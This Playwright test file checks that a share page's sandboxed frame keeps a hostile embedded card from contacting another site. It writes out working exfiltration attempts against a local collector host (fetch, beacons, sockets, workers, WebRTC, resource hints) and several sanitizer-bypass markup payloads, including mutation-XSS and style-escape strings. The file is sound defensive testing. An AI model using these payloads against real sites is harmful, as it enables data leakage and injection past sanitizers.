import { expect, type Page, test } from "@playwright/test";
import { buildFrameDocument } from "../../src/shared/plugins/frameDocument";
import { scriptHash, shareFrameCsp } from "../../src/shared/share/shareFrame";
import { collected, envelope, open, share } from "./helpers";
import { SHARE_TEST } from "./server";

/**
 * The captain's ask on INF-14511: before anything else, a framed card must not be able to send itself to another
 * site, in Chromium, Firefox and WebKit. A hostile card tries every way out a page has - loads, requests, sockets,
 * workers, forms, popups, downloads, navigation and WebRTC - and the collector, a third address, counts what arrives.
 */

/** The card's own script: a mark that it ran, then every way out it can try. */
function escapeScript(): string {
  const C = SHARE_TEST.collector;
  return `
document.body.insertAdjacentHTML("beforeend", '<p id="alive">card script ran</p><p id="devices"></p>');
var said = function (words) { document.getElementById("devices").textContent = words; };
if (!navigator.mediaDevices) said("none offered");
else navigator.mediaDevices.getUserMedia({ audio: true }).then(function () { said("opened"); }, function (error) { said("refused " + error.name); });
var L = function (v) { try { v(); } catch (e) {} };
L(function () { fetch("${C}/fetch", { mode: "no-cors" }); });
L(function () { var x = new XMLHttpRequest(); x.open("GET", "${C}/xhr"); x.send(); });
L(function () { navigator.sendBeacon("${C}/beacon", "d"); });
L(function () { new WebSocket("${C.replace("http", "ws")}/ws"); });
L(function () { new EventSource("${C}/events"); });
L(function () { new Worker("${C}/worker"); });
L(function () { new Worker(URL.createObjectURL(new Blob(["fetch('${C}/blob-worker')"]))); });
L(function () { navigator.serviceWorker.register("${C}/service-worker"); });
L(function () { document.getElementById("f").submit(); });
L(function () { window.open("${C}/open"); });
L(function () { document.getElementById("a").click(); });
L(function () { document.getElementById("d").click(); });
L(function () { var i = new Image(); i.src = "${C}/script-image"; });
L(function () { var s = document.createElement("style"); s.textContent = "body{background:url(${C}/script-style)}"; document.head.append(s); });
L(function () { var pc = new RTCPeerConnection({ iceServers: [{ urls: "turn:127.0.0.1:${SHARE_TEST.turnPort}", username: "card-data-1", credential: "x" }] }); pc.createDataChannel("x"); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }); });
L(function () { var f = document.createElement("iframe"); document.body.appendChild(f); var pc = new f.contentWindow.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${SHARE_TEST.turnPort}" }] }); pc.createDataChannel("y"); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }); });
setTimeout(function () { L(function () { top.location = "${C}/top"; }); }, 300);
setTimeout(function () { L(function () { location.href = "${C}/self"; }); }, 1500);
`;
}

/** A card body that tries to load from the collector by markup alone, then by its script. */
function hostileHtml(): string {
  const C = SHARE_TEST.collector;
  return `<p>A card that tries to reach another site.</p>
<link rel="stylesheet" href="${C}/stylesheet"><link rel="prefetch" href="${C}/prefetch"><link rel="preload" as="image" href="${C}/preload">
<link rel="preconnect" href="${C}"><link rel="dns-prefetch" href="${C}"><link rel="modulepreload" href="${C}/modulepreload">
<meta http-equiv="refresh" content="2;url=${C}/refresh">
<style>body{background:url(${C}/background)}@font-face{font-family:x;src:url(${C}/font)}p{font-family:x}</style>
<img src="${C}/image" alt=""><svg><image href="${C}/svg-image"/></svg><video poster="${C}/poster" src="${C}/video"></video><audio src="${C}/audio"></audio>
<iframe src="${C}/iframe"></iframe><object data="${C}/object"></object><embed src="${C}/embed">
<form id="f" action="${C}/form" method="post"><input name="a" value="b"></form>
<a id="a" href="${C}/anchor" target="_blank">x</a><a id="d" href="${C}/download" download>d</a>
<script src="${C}/script"></script>
<script>${escapeScript()}</script>`;
}

/** What reached the collector or its WebRTC listener, after the card had time to try everything. */
async function escapes(page: Page): Promise<string[]> {
  await page.waitForTimeout(4_000);
  return (await collected()).map((hit) => hit.what);
}

test.beforeEach(async () => {
  await collected();
});

/** The same card with its scripts left out: everything its markup alone tries to load stays in. */
test("the share page's frame keeps a hostile card's markup from reaching another site", async ({
  page,
}) => {
  const html = hostileHtml().replace(/<script[\s\S]*?<\/script>/g, "");
  const shared = await share({ ...envelope(1), title: "Hostile card", html });
  const frame = await open(page, shared.url);
  await expect(frame.getByText("A card that tries to reach another site.")).toBeVisible();
  expect(await escapes(page)).toEqual([]);
});

/**
 * Places that hide a preconnect hint from the page's search for links yet give one to the frame, each alone in a card
 * with no other link, as a card made to slip one past would be.
 */
const HIDDEN_HINTS: Record<string, (C: string) => string> = {
  noscript: (C) =>
    `<noscript><p title="</noscript><link rel=preconnect href=${C}/noscript>"></p></noscript>`,
  "a declarative shadow root": (C) =>
    `<div><template shadowrootmode="open"><link rel="preconnect" href="${C}/shadow"><p>shadow</p></template></div>`,
  srcdoc: (C) => `<iframe srcdoc="<link rel=preconnect href=${C}/srcdoc><p>srcdoc</p>"></iframe>`,
  // Review finding F1 at b3d5dc3: once written out, the second form is dropped and the link leaves its style. The
  // empty noscript keeps this failing against a clean that writes out only markup it changed.
  "markup that parses again into another tree": (C) =>
    `<noscript></noscript><form><math><mtext></form><form><mglyph><style></math><link rel=preconnect href=${C}/mutation></style>`,
};

for (const [place, hidden] of Object.entries(HIDDEN_HINTS))
  test(`a hint hidden in ${place} reaches nothing`, async ({ page }) => {
    const html = `<p>A card that hides a hint.</p>${hidden(SHARE_TEST.collector)}`;
    const shared = await share({ ...envelope(1), title: "Hostile card", html });
    const frame = await open(page, shared.url);
    await expect(frame.getByText("A card that hides a hint.")).toBeVisible();
    expect(await escapes(page)).toEqual([]);
  });

/** A stylesheet that closes its own element would let markup in past the page's cleaning: the page refuses the card. */
test("a card whose stylesheet closes its element is refused and reaches nothing", async ({
  page,
}) => {
  const style = `p{color:red}</style><link rel="preconnect" href="${SHARE_TEST.collector}/style-escape"><style>`;
  const shared = await share({ ...envelope(1), title: "Hostile card", style });
  await page.goto(shared.url);
  await expect(page.getByRole("heading", { name: "This link does not open" })).toBeVisible();
  await expect(page.locator("iframe")).toHaveCount(0);
  expect(await escapes(page)).toEqual([]);
});

/** With its scripts, the measurement below says no frame can hold it: the page shows its warning and draws nothing. */
test("a hostile card with scripts gets the warning page and reaches nothing", async ({ page }) => {
  const shared = await share({ ...envelope(1), title: "Hostile card", html: hostileHtml() });
  await page.goto(shared.url);
  await expect(
    page.getByRole("heading", { name: "This card cannot be shown on the web" }),
  ).toBeVisible();
  await expect(page.locator("iframe")).toHaveCount(0);
  expect(await escapes(page)).toEqual([]);
});

/**
 * The measurement the page's rules rest on: the frame as the page makes it, with the card's scripts on and its markup
 * whole. Its policy stops every request, so what still arrives comes over WebRTC, which no page policy covers in any
 * engine, or as a bare connection a resource hint opens, which WebKit makes outside the policy too. That is why the
 * page draws no card that carries scripts and takes every link element out of the card. A request arriving here would
 * mean the frame's policy itself broke.
 */
test("a framed card reaches another computer only through WebRTC and resource hints", async ({
  page,
}) => {
  const document = buildFrameDocument({
    csp: shareFrameCsp([await scriptHash(escapeScript())]),
    theme: "dark",
    style: "",
    html: hostileHtml(),
    language: "en",
  });
  // An incomplete link's page: the share page's own address and policy, with nothing of its own in the way.
  await page.goto(`${SHARE_TEST.page}/c/x`);
  await page.evaluate(
    ({ frame, document }) => {
      const element = window.document.createElement("iframe");
      element.setAttribute("sandbox", "allow-scripts");
      element.src = `${frame}/frame.html`;
      addEventListener("message", (event) => {
        if (event.source === element.contentWindow && event.data?.infShell === 1)
          element.contentWindow?.postMessage({ infShell: 1, document }, "*");
      });
      window.document.body.append(element);
    },
    { frame: SHARE_TEST.frame, document },
  );
  await expect(page.frameLocator("iframe").locator("#alive")).toBeVisible();
  // The approved plan for a card's camera and microphone (INF-17658): a shared card gets none.
  await expect(page.frameLocator("iframe").locator("#devices")).toHaveText(
    /^(none offered|refused \w+)$/,
  );
  const reached = await escapes(page);
  test.info().annotations.push({ type: "reached", description: JSON.stringify(reached) });
  expect(reached.filter((hit) => !hit.startsWith("udp ") && hit !== "tcp connect")).toEqual([]);
});

/**
 * The collector counts what arrives: the same card outside any frame reaches it, so a quiet collector means something.
 * The card goes without every step that takes this page elsewhere - the refresh, the form's submit and the later
 * location changes - since a page that leaves cancels its loads still waiting to start: Firefox began the image's load
 * after the form's navigation had begun and aborted it, so the collector never heard it.
 */
test("the collector hears a card that is not framed", async ({ page }) => {
  const C = SHARE_TEST.collector;
  await page.goto(`${C}/`);
  await page.evaluate(
    ({ html, script }) => {
      document.body.innerHTML = html;
      new Function(script)();
    },
    {
      html: hostileHtml()
        .replace(/<script>[\s\S]*<\/script>/, "")
        .replace(/<meta http-equiv="refresh"[^>]*>/, ""),
      script: escapeScript()
        .replace(/setTimeout[^\n]*\n/g, "")
        .replace(/^.*\.submit\(\).*\n/m, ""),
    },
  );
  expect(page.url()).toBe(`${C}/`);
  const reached = await escapes(page);
  expect(reached).toEqual(expect.arrayContaining(["GET /fetch", "GET /image", "GET /xhr"]));
});
